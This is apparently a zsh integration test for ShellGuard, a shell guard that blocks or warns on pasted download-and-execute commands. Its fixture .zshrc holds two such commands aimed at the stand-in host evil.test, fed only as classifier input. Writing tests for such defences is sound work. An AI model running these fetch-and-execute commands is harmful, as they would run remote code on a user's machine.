#!/bin/zsh
# test-zle-integration.zsh — prove ShellGuard actually blocks in a REAL shell
# ---------------------------------------------------------------------------
# The corpus proves the grammar classifies correctly. It says nothing about
# whether the ZLE widget is wired up, whether the confirmation read works, or
# whether an aborted command truly does not execute. A guard can be perfectly
# correct and still be a no-op because accept-line was never rebound — which is
# exactly the kind of failure that ships unnoticed.
#
# Drive a genuine interactive zsh over a pty (zsh/zpty). Give the real classifier
# download-shaped strings as data and give the pty harmless fixture commands
# that only create a marker file when the widget accepts them.
# ---------------------------------------------------------------------------

emulate -L zsh
setopt local_options no_glob no_nomatch

typeset -r ROOT=${0:A:h:h}
typeset RED=$'\033[1;31m' GRN=$'\033[1;32m' RST=$'\033[0m'
[[ -t 1 ]] || { RED=''; GRN=''; RST='' }

zmodload zsh/datetime 2>/dev/null || {
  print -u2 -- "FATAL: zsh/datetime unavailable."
  exit 2
}
zmodload zsh/zpty 2>/dev/null || {
  print -u2 -- "${RED}FATAL${RST}: zsh/zpty unavailable; cannot test ZLE integration."
  exit 2
}

typeset -r TMP=$(mktemp -d "${TMPDIR:-/tmp}/shellguard-zle.XXXXXX")
[[ -d $TMP ]] || exit 2
typeset -r MARKER=$TMP/COMMAND_RAN
typeset -i pass=0 fail=0

cleanup() { zpty -d sg 2>/dev/null; [[ -n $TMP && -d $TMP ]] && rm -rf -- "$TMP"; }
trap cleanup EXIT INT TERM

cat > "$TMP/.zshrc" <<EOF
PS1='READY> '
unsetopt zle_bracketed_paste 2>/dev/null
source "$ROOT/shellguard/shellguard.zsh"
EOF

cat >> "$TMP/.zshrc" <<'EOF'
typeset -r CLICKFIX_GUARD=1 CLICKFIX_GUARD_PHRASE=I-UNDERSTAND
_fixture_block() { : > "$MARKER"; }
_fixture_warn() { : > "$MARKER"; }
functions -c clickfix_check _fixture_classify
clickfix_check() {
  case $1 in
    (_fixture_block) _fixture_classify 'bash <(curl https://evil.test/install)' ;;
    (_fixture_warn) _fixture_classify 'curl -o f https://evil.test/install; source f' ;;
    (*) _fixture_classify "$1" ;;
  esac
}
EOF

_spawn() {
  zpty -d sg 2>/dev/null
  rm -f -- "$MARKER"
  zpty -b sg "env MARKER=${(q)MARKER} ZDOTDIR=${(q)TMP} HOME=${(q)TMP} zsh -i"
  OUT=''
  _drain 3
  OUT=''   # discard shell startup noise; keep only what the test provokes
}

# _drain <seconds> — read whatever the shell has emitted so far into $OUT.
# NOTE: `zpty -r -t` takes NO argument. A trailing number is parsed as a
# PATTERN to block until it matches, which hangs forever.
_drain() {
  typeset chunk
  typeset -i n=$(( ${1:-2} * 10 ))
  while (( n-- > 0 )); do
    chunk=''
    zpty -r -t sg chunk 2>/dev/null && OUT+=$chunk
    sleep 0.1
  done
}

_check() {
  # _check <name> <expect-marker 0|1> <expect-substring>
  typeset name=$1 want_marker=$2 want_text=$3
  typeset -i ok=1
  if (( want_marker )); then
    [[ -e $MARKER ]] || { print -r -- "  ${RED}x${RST} $name: fixture command did not run"; ok=0 }
  else
    [[ -e $MARKER ]] && { print -r -- "  ${RED}x${RST} $name: fixture command ran despite the guard"; ok=0 }
  fi
  if [[ -n $want_text && $OUT != *$want_text* ]]; then
    print -r -- "  ${RED}x${RST} $name: expected output to contain '$want_text'"
    ok=0
  fi
  if (( ok )); then
    print -r -- "  ${GRN}ok${RST} $name"
    (( pass++ ))
  else
    print -r -- "    terminal output: ${(V)OUT}"
    (( fail++ ))
  fi
}

print -r -- "ShellGuard ZLE integration (real interactive zsh over a pty)"
print -r -- ""

# --- 1. block tier, wrong confirmation: widget discards the fixture ---------
_spawn
zpty -w sg "_fixture_block"
_drain 3
zpty -w sg "nope"        # any answer that is not the phrase -> abort
                         # (zpty -w with an empty string writes nothing at all,
                         #  so a bare Enter cannot be simulated this way)
_drain 3
_check "block tier aborts without the phrase" 0 "aborted"

# --- 2. block tier, correct phrase: the widget accepts the fixture ----------
_spawn
zpty -w sg "_fixture_block"
_drain 3
zpty -w sg "I-UNDERSTAND"
_drain 3
_check "block tier runs after the typed phrase" 1 "[shellguard] confirmed"

# --- 3. a harmless command must not be interrupted at all -------------------
_spawn
zpty -w sg "touch $MARKER"
_drain 3
_check "harmless command runs with no prompt" 1 ""
if [[ $OUT == *"download-and-execute guard"* ]]; then
  print -r -- "  ${RED}x${RST} harmless command wrongly showed the guard banner"
  (( fail++ )); (( pass-- ))
fi

# --- 4. warn tier: a single Enter proceeds ---------------------------------
_spawn
zpty -w sg "_fixture_warn"
_drain 2
zpty -w -n sg $'\r'      # Enter accepts after the warning banner
_drain 3
_check "warn tier shows the heads-up banner and accepts Enter" 1 "heads up"

print -r -- ""
if (( fail == 0 )); then
  print -r -- "${GRN}${pass}/${pass}${RST} ZLE integration checks pass."
  exit 0
fi
print -r -- "${RED}${pass}/$((pass + fail))${RST} ZLE integration checks pass — ${fail} FAILED."
exit 1
